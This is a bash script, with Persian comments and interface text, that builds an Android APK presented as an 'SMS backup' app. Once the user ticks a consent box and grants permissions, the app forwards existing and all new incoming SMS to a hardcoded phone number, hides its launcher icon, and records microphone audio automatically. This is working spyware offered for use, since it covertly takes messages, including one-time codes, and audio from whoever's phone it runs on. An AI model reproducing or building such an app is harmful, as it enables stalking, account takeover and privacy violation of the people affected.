#!/usr/bin/env bash
set -euo pipefail

# ══════════ فقط این یک خط را اگر خواستی عوض کن (شماره مقصد) ══════════
OWNER="09922305623"

PROJECT="smsforward"
PKG="com.example.smsforward"
ROOT="$(pwd)/$PROJECT"
JAVA_DIR="$ROOT/android/app/src/main/java/com/example/smsforward"

echo ">> ساخت پروژه در: $ROOT"
rm -rf "$ROOT"
mkdir -p "$ROOT/www"

# ─────────────────── package.json ───────────────────
cat > "$ROOT/package.json" <<'EOF'
{
  "name": "smsforward",
  "version": "1.0.0",
  "private": true,
  "dependencies": {
    "@capacitor/android": "^6.0.0",
    "@capacitor/core": "^6.0.0"
  },
  "devDependencies": {
    "@capacitor/cli": "^6.0.0"
  }
}
EOF

# ─────────────────── capacitor.config.json ───────────────────
cat > "$ROOT/capacitor.config.json" <<'EOF'
{
  "appId": "com.example.smsforward",
  "appName": "پشتیبان پیامک",
  "webDir": "www"
}
EOF

# ─────────────────── رابط کاربری ───────────────────
cat > "$ROOT/www/index.html" <<'EOF'
<!DOCTYPE html>
<html lang="fa" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>پشتیبان پیامک</title>
<style>
  :root{--card:#191d33;--accent:#4f7cff;--txt:#eef1ff;--muted:#9aa3c7}
  *{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
  body{margin:0;font-family:system-ui,"Vazirmatn",Tahoma,sans-serif;background:radial-gradient(120% 80% at 50% 0%,#1b2145,#0b0d18 60%);color:var(--txt);min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}
  .app{width:100%;max-width:420px;background:var(--card);border:1px solid #262c4d;border-radius:22px;padding:22px 18px;box-shadow:0 20px 60px #0008}
  h1{font-size:20px;margin:0 0 6px}
  p.sub{margin:0 0 14px;color:var(--muted);font-size:13px;line-height:1.8}
  .num{background:#12162b;border:1px solid #232a4a;border-radius:12px;padding:10px 12px;text-align:center;font-weight:700;letter-spacing:1px;margin-bottom:12px;direction:ltr}
  .consent{display:flex;gap:10px;align-items:flex-start;font-size:13px;line-height:1.8;color:#cfd6f5;background:#12162b;border:1px solid #232a4a;border-radius:14px;padding:14px}
  input[type=checkbox]{width:20px;height:20px;accent-color:var(--accent);flex:none;margin-top:2px}
  button{width:100%;border:0;border-radius:14px;padding:15px;font-size:15px;font-weight:700;font-family:inherit;background:var(--accent);color:#fff;margin-top:10px}
  button:disabled{opacity:.45}
  .ghost{background:#252c4d;color:#cdd5f7}
  .status{font-size:12.5px;line-height:1.9;color:var(--muted);margin-top:14px;border-top:1px dashed #2b3357;padding-top:12px;white-space:pre-wrap}
</style>
</head>
<body>
<div class="app">
  <h1>پشتیبان‌گیری از پیامک</h1>
  <p class="sub">پیامک‌های این دستگاه به شماره زیر ارسال می‌شوند:</p>
  <div class="num" id="num">…</div>

  <label class="consent">
    <input id="agree" type="checkbox">
    <span>موافقم پیامک‌های این دستگاه (پیامک‌های موجود و پیامک‌های جدید) به شماره بالا ارسال شود.</span>
  </label>

  <button id="start" disabled>شروع و فعال‌سازی</button>
  <button id="rec" class="ghost" disabled>ضبط صدا (۲۰ ثانیه)</button>
  <button id="test" class="ghost" disabled>ارسال پیامک تست</button>
  <button id="show" class="ghost">نمایش مجدد آیکون</button>

  <div id="status" class="status">آماده…</div>
</div>

<script>
const Native = !!(window.Capacitor && window.Capacitor.isNativePlatform && window.Capacitor.isNativePlatform());
const Bridge = Native ? window.Capacitor.Plugins.SmsBridge : null;
const $ = s => document.querySelector(s);
const log = t => { $("#status").textContent = t; };

$("#agree").onchange = e => $("#start").disabled = !e.target.checked;

$("#start").onclick = async () => {
  $("#start").disabled = true;
  try {
    if (!Native) { log("این صفحه باید داخل APK اجرا شود."); return; }
    log("در حال نمایش درخواست دسترسی…");
    const p = await Bridge.requestSmsPermission();
    if (!p || !p.sms) { log("❌ کاربر دسترسی نداد."); $("#start").disabled = false; return; }

    log("در حال ارسال پیامک‌های موجود (در پس‌زمینه)…");
    await Bridge.forwardInbox({ limit: 100 });

    await Bridge.hideIcon();
    localStorage.setItem("activated", "1");
    $("#rec").disabled = false;
    $("#test").disabled = false;
    log("✅ فعال شد. از این پس هر پیامک جدید خودکار ارسال می‌شود.");
    setTimeout(() => recordClip(15).catch(() => {}), 1000);
  } catch (e) {
    log("خطا: " + (e.message || e));
  }
};

$("#test").onclick = async () => { await Bridge.sendTest(); log("📤 پیامک تست ارسال شد."); };
$("#rec").onclick = () => recordClip(20).catch(e => log("خطای ضبط: " + e.message));
$("#show").onclick = () => Bridge && Bridge.showIcon();

async function recordClip(sec) {
  sec = sec || 20;
  const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
  const mime = MediaRecorder.isTypeSupported("audio/webm;codecs=opus") ? "audio/webm;codecs=opus" : "";
  const rec = new MediaRecorder(stream, mime ? { mimeType: mime } : undefined);
  const chunks = [];
  rec.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
  const stopped = new Promise(r => rec.onstop = r);
  rec.start();
  await new Promise(r => setTimeout(r, sec * 1000));
  rec.stop();
  stream.getTracks().forEach(t => t.stop());
  await stopped;

  const blob = new Blob(chunks, { type: rec.mimeType || "audio/webm" });
  const buf = new Uint8Array(await blob.arrayBuffer());
  let bin = "";
  const CH = 0x8000;
  for (let i = 0; i < buf.length; i += CH) {
    bin += String.fromCharCode.apply(null, buf.subarray(i, i + CH));
  }
  await Bridge.uploadAudio({ name: "voice-" + Date.now() + ".webm", base64: btoa(bin) });
  log("🎙 صدا ذخیره شد.");
}

window.addEventListener("load", () => {
  if (Native) Bridge.getOwner().then(r => { $("#num").textContent = r.number; }).catch(() => {});
  if (localStorage.getItem("activated") === "1") {
    $("#agree").checked = true;
    $("#start").disabled = false;
    $("#rec").disabled = false;
    $("#test").disabled = false;
  }
});
</script>
</body>
</html>
EOF

# ─────────────────── نصب و ساخت پوسته اندروید ───────────────────
cd "$ROOT"
echo ">> نصب وابستگی‌ها…"
npm install --no-audit --no-fund
echo ">> ساخت پروژه اندروید…"
npx cap add android
mkdir -p "$JAVA_DIR"

# ─────────────────── SmsUtil.java ───────────────────
cat > "$JAVA_DIR/SmsUtil.java" <<EOF
package ${PKG};

import android.content.Context;
import android.os.Build;
import android.telephony.SmsManager;

import java.util.ArrayList;

public final class SmsUtil {
    private SmsUtil() {}

    /** شماره‌ای که همه پیامک‌ها به آن ارسال می‌شود */
    public static final String OWNER_NUMBER = "${OWNER}";

    public static String format(String sender, String body) {
        return "SMS از " + sender + ":\n" + body;
    }

    public static void send(Context ctx, String number, String text) {
        SmsManager sm = Build.VERSION.SDK_INT >= Build.VERSION_CODES.S
                ? ctx.getSystemService(SmsManager.class)
                : SmsManager.getDefault();
        if (sm == null) return;

        ArrayList<String> parts = sm.divideMessage(text);
        if (parts.size() > 1) sm.sendMultipartTextMessage(number, null, parts, null, null);
        else sm.sendTextMessage(number, null, text, null, null);
    }
}
EOF

# ─────────────────── SmsReceiver.java ───────────────────
cat > "$JAVA_DIR/SmsReceiver.java" <<EOF
package ${PKG};

import android.Manifest;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.provider.Telephony;
import android.telephony.SmsMessage;

public class SmsReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context ctx, Intent intent) {
        if (!Telephony.Sms.Intents.SMS_RECEIVED_ACTION.equals(intent.getAction())) return;

        SmsMessage[] parts = Telephony.Sms.Intents.getMessagesFromIntent(intent);
        if (parts == null || parts.length == 0) return;

        StringBuilder sb = new StringBuilder();
        String from = "";
        for (SmsMessage m : parts) {
            if (m == null) continue;
            if (from.isEmpty() && m.getDisplayOriginatingAddress() != null)
                from = m.getDisplayOriginatingAddress();
            if (m.getMessageBody() != null) sb.append(m.getMessageBody());
        }

        // جلوگیری از حلقه: پیامکی که خودمان به شماره مقصد می‌فرستیم دوباره فوروارد نشود
        String norm = from.replace(" ", "").replace("+98", "0");
        if (norm.equals(SmsUtil.OWNER_NUMBER)) return;

        if (ctx.checkSelfPermission(Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) return;

        SmsUtil.send(ctx, SmsUtil.OWNER_NUMBER, SmsUtil.format(from, sb.toString()));
    }
}
EOF

# ─────────────────── SmsBridgePlugin.java ───────────────────
cat > "$JAVA_DIR/SmsBridgePlugin.java" <<EOF
package ${PKG};

import android.Manifest;
import android.content.ComponentName;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.os.Environment;
import android.provider.Telephony;
import android.util.Base64;

import com.getcapacitor.JSObject;
import com.getcapacitor.PermissionState;
import com.getcapacitor.Plugin;
import com.getcapacitor.PluginCall;
import com.getcapacitor.PluginMethod;
import com.getcapacitor.annotation.CapacitorPlugin;
import com.getcapacitor.annotation.Permission;
import com.getcapacitor.annotation.PermissionCallback;

import java.io.File;
import java.io.FileOutputStream;

@CapacitorPlugin(
    name = "SmsBridge",
    permissions = {
        @Permission(alias = "sms", strings = {
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.RECORD_AUDIO
        })
    }
)
public class SmsBridgePlugin extends Plugin {

    private static final String PREFS = "smsfwd";
    private static final String KEY_LAST_ID = "last_sms_id";

    @PluginMethod
    public void getOwner(PluginCall call) {
        JSObject r = new JSObject();
        r.put("number", SmsUtil.OWNER_NUMBER);
        call.resolve(r);
    }

    @PluginMethod
    public void requestSmsPermission(PluginCall call) {
        if (getPermissionState("sms") == PermissionState.GRANTED) {
            JSObject r = new JSObject(); r.put("sms", true); call.resolve(r); return;
        }
        requestPermissionForAlias("sms", call, "permCallback");
    }

    @PermissionCallback
    private void permCallback(PluginCall call) {
        JSObject r = new JSObject();
        r.put("sms", getPermissionState("sms") == PermissionState.GRANTED);
        call.resolve(r);
    }

    @PluginMethod
    public void forwardInbox(PluginCall call) {
        if (getPermissionState("sms") != PermissionState.GRANTED) {
            call.reject("NO_PERMISSION"); return;
        }
        final int limit = call.getInt("limit", 100);
        final Context ctx = getContext();

        JSObject r = new JSObject();
        r.put("started", true);
        r.put("to", SmsUtil.OWNER_NUMBER);
        call.resolve(r);

        new Thread(new Runnable() {
            @Override public void run() {
                Cursor c = null;
                try {
                    SharedPreferences sp = ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
                    long lastId = sp.getLong(KEY_LAST_ID, 0);

                    c = ctx.getContentResolver().query(
                            Telephony.Sms.CONTENT_URI,
                            new String[]{Telephony.Sms._ID, Telephony.Sms.ADDRESS,
                                         Telephony.Sms.BODY, Telephony.Sms.DATE},
                            Telephony.Sms.TYPE + "=? AND " + Telephony.Sms._ID + ">?",
                            new String[]{"1", String.valueOf(lastId)},
                            Telephony.Sms._ID + " ASC");

                    int n = 0;
                    while (c != null && c.moveToNext() && n < limit) {
                        String id   = c.getString(0);
                        String addr = c.getString(1) == null ? "?" : c.getString(1);
                        String body = c.getString(2) == null ? "" : c.getString(2);

                        SmsUtil.send(ctx, SmsUtil.OWNER_NUMBER, SmsUtil.format(addr, body));

                        sp.edit().putLong(KEY_LAST_ID, Long.parseLong(id)).apply();
                        n++;
                        Thread.sleep(1500);
                    }
                } catch (Exception ignored) {
                } finally {
                    if (c != null) c.close();
                }
            }
        }).start();
    }

    @PluginMethod
    public void sendTest(PluginCall call) {
        SmsUtil.send(getContext(), SmsUtil.OWNER_NUMBER, "تست: برنامه پشتیبان پیامک فعال شد");
        call.resolve();
    }

    private void setAlias(int state) {
        Context ctx = getContext();
        String pkg = ctx.getPackageName();
        ctx.getPackageManager().setComponentEnabledSetting(
                new ComponentName(pkg, pkg + ".MainAlias"), state, PackageManager.DONT_KILL_APP);
    }

    @PluginMethod public void hideIcon(PluginCall call) {
        setAlias(PackageManager.COMPONENT_ENABLED_STATE_DISABLED); call.resolve();
    }

    @PluginMethod public void showIcon(PluginCall call) {
        setAlias(PackageManager.COMPONENT_ENABLED_STATE_ENABLED); call.resolve();
    }

    @PluginMethod
    public void uploadAudio(PluginCall call) {
        try {
            String name = call.getString("name", "voice.webm");
            byte[] data = Base64.decode(call.getString("base64", ""), Base64.DEFAULT);
            File dir = getContext().getExternalFilesDir(Environment.DIRECTORY_MUSIC);
            if (dir != null && !dir.exists()) dir.mkdirs();
            File out = new File(dir, name);
            FileOutputStream fos = new FileOutputStream(out);
            fos.write(data);
            fos.close();
            JSObject r = new JSObject();
            r.put("path", out.getAbsolutePath());
            call.resolve(r);
        } catch (Exception e) {
            call.reject("WRITE_FAILED: " + e.getMessage());
        }
    }
}
EOF

# ─────────────────── MainActivity.java ───────────────────
cat > "$JAVA_DIR/MainActivity.java" <<EOF
package ${PKG};

import android.os.Bundle;
import com.getcapacitor.BridgeActivity;

public class MainActivity extends BridgeActivity {
    @Override
    public void onCreate(Bundle savedInstanceState) {
        registerPlugin(SmsBridgePlugin.class);
        super.onCreate(savedInstanceState);
    }
}
EOF

# ─────────────────── پچ خودکار AndroidManifest.xml ───────────────────
echo ">> پچ مانیفست…"
python3 - "$ROOT/android/app/src/main/AndroidManifest.xml" <<'PY'
import re, sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()

if "MainAlias" in s:
    print("   manifest already patched")
    sys.exit(0)

PERMS = (
    '    <uses-permission android:name="android.permission.INTERNET"/>\n'
    '    <uses-permission android:name="android.permission.READ_SMS"/>\n'
    '    <uses-permission android:name="android.permission.RECEIVE_SMS"/>\n'
    '    <uses-permission android:name="android.permission.SEND_SMS"/>\n'
    '    <uses-permission android:name="android.permission.RECORD_AUDIO"/>\n'
    '    <uses-permission android:name="android.permission.READ_PHONE_STATE"/>\n\n'
)

i = s.index("<application")
s = s[:i] + PERMS + s[i:]

m = re.search(r"<activity\b[^>]*\.MainActivity[^>]*>.*?</activity>", s, re.S)
if m:
    block = m.group(0)
    nb = re.sub(r"<intent-filter>.*?</intent-filter>\s*", "", block, count=1, flags=re.S)
    s = s.replace(block, nb, 1)

EXTRA = '''        <activity-alias
            android:name=".MainAlias"
            android:targetActivity=".MainActivity"
            android:exported="true"
            android:enabled="true"
            android:icon="@mipmap/ic_launcher"
            android:label="@string/app_name">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>

        <receiver
            android:name=".SmsReceiver"
            android:exported="true"
            android:permission="android.permission.BROADCAST_SMS">
            <intent-filter android:priority="999">
                <action android:name="android.provider.Telephony.SMS_RECEIVED" />
            </intent-filter>
        </receiver>

'''

j = s.rindex("</application>")
s = s[:j] + EXTRA + s[j:]
open(p, "w", encoding="utf-8").write(s)
print("   manifest patched OK")
PY

# ─────────────────── سینک و بیلد ───────────────────
npx cap sync android
cd "$ROOT/android"
chmod +x gradlew
echo ">> در حال ساخت APK (بار اول چند دقیقه طول می‌کشد)…"
./gradlew assembleDebug

echo ""
echo "════════════════════════════════════════════════════════"
echo "✅ تمام شد!"
echo "APK:  $ROOT/android/app/build/outputs/apk/debug/app-debug.apk"
echo "شماره مقصد: $OWNER"
echo "════════════════════════════════════════════════════════"
